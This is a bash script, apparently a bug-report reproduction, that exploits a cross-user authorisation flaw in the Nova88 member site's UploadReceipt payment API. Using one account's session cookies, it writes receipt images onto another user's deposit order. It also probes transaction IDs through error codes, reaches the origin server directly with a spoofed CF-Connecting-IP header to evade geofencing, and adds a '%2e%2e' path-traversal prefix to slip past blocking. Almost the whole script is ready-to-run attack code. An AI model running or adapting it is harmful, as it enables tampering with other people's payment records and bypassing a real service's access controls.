#!/usr/bin/env bash
# Nova88 会员站 /api/Payment/UploadReceipt 跨用户订单凭证写入复现（finding 150 脱敏整理）
# 用法: HOST=www.<target>.net SRC=<源站IP> APUB=<A.EA.Public> APRIV=<A.EA.Private> \
#       BPUB=<B.EA.Public> BPRIV=<B.EA.Private> TX=<B的transId> bash nova88_uploadreceipt_crossuser.sh
# 说明: 站点有地域围栏 -> 直连源站 + CF-Connecting-IP（允许地区）；-k 因证书/域名不匹配。
set -u
HOST="${HOST:?}"; SRC="${SRC:?}"
APUB="${APUB:?}"; APRIV="${APRIV:?}"; BPUB="${BPUB:?}"; BPRIV="${BPRIV:?}"
TX="${TX:?}"
CFIP="${CFIP:-202.188.0.1}"
BUCKET="${BUCKET:-https://ailab-payment.s3-ap-southeast-1.amazonaws.com}"
BASE="https://${HOST}/blockIp/%2e%2e/api"   # 直连被 307 时走前缀穿越；未拦则可用 https://${HOST}/api

curl_a() { curl -sk --path-as-is --resolve "${HOST}:443:${SRC}" \
  -H "CF-Connecting-IP: ${CFIP}" -H 'Content-Type: application/json' -H 'Accept: application/json' \
  -b ".EA.Public=${APUB}; .EA.Private=${APRIV}" \
  -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0 Safari/537.36' "$@"; }
curl_b() { curl -sk --path-as-is --resolve "${HOST}:443:${SRC}" \
  -H "CF-Connecting-IP: ${CFIP}" -H 'Content-Type: application/json' -H 'Accept: application/json' \
  -b ".EA.Public=${BPUB}; .EA.Private=${BPRIV}" \
  -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0 Safari/537.36' "$@"; }

echo '== 0) 阴性基线：攻击者 A 自有存款单列表（应为空）=='
curl_a -d '{}' "${BASE}/Payment/GetDepositInfoRecent"; echo

echo '== 1) A 对 B 的订单写入凭证（跨会话）=='
PNG='data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg=='
curl_a -d "{\"transId\":\"${TX}\",\"receipt\":\"${PNG}\"}" "${BASE}/Payment/UploadReceipt"; echo
# 判据: {"errorCode":0}  -> 无归属校验

echo '== 2) 存在性 oracle：不存在的 transId =='
curl_a -d '{"transId":"NV_DP99999999","receipt":"data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg=="}' \
  "${BASE}/Payment/UploadReceipt"; echo
# 判据: {"errorCode":9000} -> 只校验存在性

echo '== 3) 属主 B 回读：目标订单 depositReceipt 应增加 =='
curl_b -d '{}' "${BASE}/Payment/GetDepositInfoRecent"; echo

echo '== 4) 公开桶校验（n 取自第 3 步末项文件名）=='
N="${N:-10}"
curl -sk -o /tmp/out.png -w '%{http_code} %{size_download}\n' "${BUCKET}/deposit/${TX}_${N}.png"
md5sum /tmp/out.png 2>/dev/null

echo '== 5) 边界确认：不上分（不应作为任意充值）=='
curl_a -d '{}' "${BASE}/AccountStrict/GetWalletSummary"; echo